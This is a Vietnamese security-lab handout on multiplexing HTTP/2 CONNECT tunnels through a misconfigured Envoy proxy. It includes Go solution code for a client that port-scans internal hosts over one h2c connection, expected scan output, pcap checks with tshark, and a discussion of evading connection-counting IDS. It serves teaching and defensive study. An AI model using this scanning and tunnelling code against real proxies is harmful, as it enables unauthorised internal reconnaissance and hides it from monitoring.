# CP1 — Một kết nối, nhiều stream (multiplexing)

## Sinh viên học được gì

- Vì sao HTTP/2 CONNECT gộp được **nhiều tunnel trên một kết nối TCP**, trong khi
  HTTP/1 thì không.
- Điều đó bắt nguồn từ **tính chất giao thức** (multiplexing) chứ không phải một
  "bug" đơn lẻ — và vì sao tính chất đó khiến việc giám sát theo từng tunnel khó
  hơn.
- Cách đọc một pcap h2c để **tự chứng minh** điều mình vừa nói, không tin miệng.

Kết thúc CP1 bạn phải trả lời được: *"nhìn vào đâu trong capture để biết đây là
multiplexing chứ không phải nhiều kết nối rời rạc?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến multiplexing xảy ra

Thứ cần xác nhận ở CP1 không phải "proxy bị hack", mà là **proxy chấp nhận nói
HTTP/2 CONNECT và cho ghép tunnel**. Đây là bậc thang đầu tiên của chuỗi tấn công.

Ba tính chất phải đồng thời đúng thì mới có multiplexing tunnel, và mỗi tính chất
neo vào một chỗ cụ thể (xem `victim/envoy.insecure.yaml`):

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Listener nói HTTP/2 | `codec_type: HTTP2` | HTTP/1 không có khái niệm stream → không multiplex được |
| Chấp nhận extended CONNECT | `allow_connect: true` | mặc định Envoy từ chối CONNECT trên h2; bật cờ này mới cho tunnel |
| Route khớp mọi CONNECT | `connect_matcher: {}` | không cờ này thì CONNECT không có cluster để đi tiếp |

Điểm mấu chốt để hiểu **vì sao**: trong HTTP/1, `CONNECT` chiếm trọn cả kết nối
TCP — một tunnel là một socket. Trong HTTP/2, `CONNECT` sống **bên trong một
stream**, mà stream chỉ là một luồng logic độc lập nằm chung một kết nối. Nên khi
codec là HTTP/2 và `allow_connect` bật, không có gì ngăn client mở stream 1, 3,
5, 7… mỗi stream một tunnel, tất cả trên **một** TCP.

Chuẩn bị để quan sát:

```bash
cd lab/lab09-http2-connect
./script.sh up
docker compose ps                 # chờ proxy = healthy (admin /ready = LIVE)
docker compose restart observer   # reset capture.pcap cho riêng CP1
```

> **Chạy các lệnh tấn công trong web terminal.** Mở `http://127.0.0.1:7681` trên
> trình duyệt → bạn có một shell **bên trong container `attacker`** (thư mục
> `/app`). Mọi lệnh `client` / `tshark` bên dưới gõ **thẳng** ở đó — không cần
> `docker compose exec`. (`./script.sh up` và các lệnh `docker compose ...` ở trên
> là lệnh **host**, chạy ngoài terminal.)

---

## 2. Payload — client dựng gì và vì sao nó chui qua được

```bash
client -mode scan
```

Payload không phải một chuỗi ma thuật; nó là **một chuỗi frame HTTP/2 dựng đúng
thứ tự**. Code attacker (`attacker/attack.go` đứng trên plumbing `h2conn.go`) làm
đúng những gì một client h2c prior-knowledge phải làm, và mỗi bước có lý do:

1. `Dial` **một lần** (`net.DialTimeout`) → mọi tunnel sau đó buộc phải dùng chung
   socket này; đây chính là thứ tạo ra bằng chứng multiplexing ở bước 3.
2. Gửi HTTP/2 preface + `SETTINGS` → khai báo "tôi nói h2c thẳng, không cần
   Upgrade".
3. Đọc `SETTINGS` của proxy để lấy `MAX_CONCURRENT_STREAMS` → biết trần stream mà
   tôn trọng (quan trọng ở CP2b).
4. Phát các `HEADERS` với `:method = CONNECT`, `:authority = internal-a:port`
   trên **stream-id lẻ tăng dần** (1, 3, 5, 7) → mỗi HEADERS mở một tunnel mới
   trên cùng kết nối.

Vì sao nó có tác dụng: proxy đã bật `allow_connect` nên nó **không** coi CONNECT
trên h2 là lỗi; `connect_matcher: {}` khớp mọi `:authority` nên proxy nhận và định
tuyến từng stream. Client không khai thác lỗi bộ nhớ hay chuỗi lạ — nó chỉ **dùng
đúng giao thức mà proxy đã tình nguyện mở**.

Output mong đợi (đích lấy từ `attacker/targets.txt`):

```text
# connected h2c to proxy:10000 ; server MAX_CONCURRENT_STREAMS=2
internal-a:80          open       status 200
internal-a:9999        closed     status 503
internal-a:81          closed     status 503
internal-a:82          closed     status 503
```

CP1 chỉ dùng `scan`: mở CONNECT rồi phân loại, **không** gửi DATA và **không** lấy
flag — đó là việc của CP2.

> **`client` là skeleton bạn phải hoàn thành.** File `attacker/attack.go` để trống
> 6 block (mỗi block một `panic("TODO(cpN)…")` kèm gợi ý). Chạy `client` khi chưa
> điền sẽ panic ngay ở block đầu. Tự viết từ gợi ý trước; kẹt thì xem "Đáp án"
> dưới đây, dán vào, `./script.sh up` (rebuild) rồi chạy lại. Muốn đối chiếu bản
> chạy sẵn: `client-solution` (hoặc `LAB09_CLIENT=client-solution ./script.sh cp1`).
> `Throttle()` được để sẵn làm ví dụ mẫu — hãy học nó để viết `Scan()`.

### Đáp án — các block của CP1

Nguồn đầy đủ: `attacker/attack_solution.go`. Tất cả là method của `*Conn` trong
`package main`.

**`readServerSettings` (B1 — bắt tay):** đọc tới SETTINGS của server, lấy cap, ACK.

```go
func (c *Conn) readServerSettings() error {
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			return err
		}
		sf, ok := f.(*http2.SettingsFrame)
		if !ok || sf.IsAck() {
			continue
		}
		if v, ok := sf.Value(http2.SettingMaxConcurrentStreams); ok {
			c.maxStreams = v
		}
		return c.fr.WriteSettingsAck()
	}
}
```

**`allocID`:** stream-id client là số lẻ tăng dần. Dùng bởi mọi hàm mở stream.

```go
func (c *Conn) allocID() uint32 {
	id := c.nextID
	c.nextID += 2
	return id
}
```

**`writeConnect`:** dựng CONNECT HEADERS. `EndStream=false` để tunnel còn nhận DATA
— nếu `true`, stream đóng ngay, không tunnel được. Dùng bởi `Scan`/`Throttle`/`Tunnel`.

```go
func (c *Conn) writeConnect(streamID uint32, authority string) error {
	c.hbuf.Reset()
	c.henc.WriteField(hpack.HeaderField{Name: ":method", Value: "CONNECT"})
	c.henc.WriteField(hpack.HeaderField{Name: ":authority", Value: authority})
	return c.fr.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: c.hbuf.Bytes(),
		EndHeaders:    true,
		EndStream:     false,
	})
}
```

**`Scan`:** chia targets thành đợt ≤ `maxStreams` (tôn trọng cap), mỗi đợt mở nhiều
CONNECT trên **một** conn rồi `collect` với `freeSlots=true` để RST giải phóng slot
(vì sao: xem CP2b). Đây là bằng chứng multiplexing của CP1.

```go
func (c *Conn) Scan(targets []string) []Result {
	max := int(c.maxStreams)
	if max < 1 {
		max = 1
	}
	var out []Result
	for i := 0; i < len(targets); i += max {
		end := i + max
		if end > len(targets) {
			end = len(targets)
		}
		ids := map[uint32]string{}
		for _, t := range targets[i:end] {
			id := c.allocID()
			if err := c.writeConnect(id, t); err != nil {
				out = append(out, Result{t, "error", err.Error()})
				continue
			}
			ids[id] = t
		}
		out = append(out, c.collect(ids, true, "error", "")...)
	}
	return out
}
```

Nhớ thêm import `time` và `golang.org/x/net/http2/hpack` khi dùng.

---

## 3. Kết quả — nhìn vào pcap và nó chứng minh điều gì

Đọc capture ngay trong web terminal (không cần GUI). Mở `http://127.0.0.1:7681`,
capture đã mount read-only tại `/out/capture.pcap`:

```bash
tshark -r /out/capture.pcap -d 'tcp.port==10000,http2' \
  -Y 'http2.headers.method=="CONNECT"' \
  -T fields -e tcp.stream -e http2.streamid -e http2.headers.authority
```

Mong đợi: **cùng một** giá trị `tcp.stream` cho tất cả dòng, các `http2.streamid`
= 1, 3, 5, 7. Đó chính là hình ảnh của multiplexing: nhiều CONNECT nằm trong một
luồng TCP.

Tuỳ chọn (Wireshark GUI trên host): mở `capture/capture.pcap` → chuột phải một gói
→ **Decode As…** → cổng **10000** → **HTTP2**. Không có bước Decode As, pcap chỉ
hiện TCP thô và CP1 trông như rỗng dù dữ liệu đúng — h2c chạy trên cổng phi chuẩn
10000 nên Wireshark không tự nhận diện.

| Kiểm tra | PASS cần thấy | Chứng minh điều gì |
| --- | --- | --- |
| Số luồng TCP mang CONNECT | đúng **1** | nhiều tunnel dùng chung một kết nối |
| Số CONNECT stream trong luồng đó | ≥ 2 (ở đây 4: id 1,3,5,7) | thật sự multiplex, không phải trùng hợp |
| Stream-id | lẻ, tăng dần | đúng quy ước stream do client khởi tạo (RFC 7540) |

**Đối chứng HTTP/1 để thấy điểm khác biệt.** Một forward proxy HTTP/1 cần **một
TCP cho mỗi tunnel**: hai tunnel = hai luồng TCP. Minh hoạ khái niệm (chạy hai lần
→ hai luồng):

```bash
curl -p -x http://PROXY:PORT https://TARGET
```

Proxy trong lab là h2c thuần nên phần H1 chỉ là đối chứng khái niệm — không cần
dựng thêm dịch vụ. Ý nghĩa an ninh: HTTP/2 gộp N tunnel lên một kết nối, nên bộ
giám sát đếm-kết-nối hoặc chặn-theo-socket **mất khả năng thấy từng tunnel**.

**Tàng hình (lợi ích song song của kẻ tấn công).** Đây chính là hệ quả phòng thủ
của multiplexing: toàn bộ cuộc quét/tunnel ở CP1–CP2b nằm trong các stream của
**một** kết nối h2c. Một IDS đếm số kết nối, hay không bóc tách được HTTP/2, chỉ
thấy "một kết nối bình thường" — không thấy 4 lần dò cổng bên trong. Bạn tự kiểm
chứng ngay ở pcap CP1: cùng một `tcp.stream`, nhiều `CONNECT` — nếu bảng đếm dựa
trên số flow TCP, nó báo **1**, che mất cả chiến dịch.

Kiểm tra frame (tuỳ chọn) — xem mọi frame client đọc được:

```bash
LAB09_DEBUG=1 client -mode scan
```

---

## Bài nộp và kết luận

Nộp `capture.pcap` (hoặc ảnh Wireshark sau Decode As → HTTP2), danh sách stream-id
CONNECT trong cùng một `tcp.stream`, kèm một câu kết luận **giải thích tại sao**:
nhiều tunnel `CONNECT` được multiplex trên **một** kết nối TCP là do HTTP/2 chạy
CONNECT bên trong stream (khác HTTP/1 chiếm trọn socket), và proxy đã bật
`allow_connect` + khớp mọi CONNECT — chứ không phải nhiều kết nối riêng lẻ tình cờ.
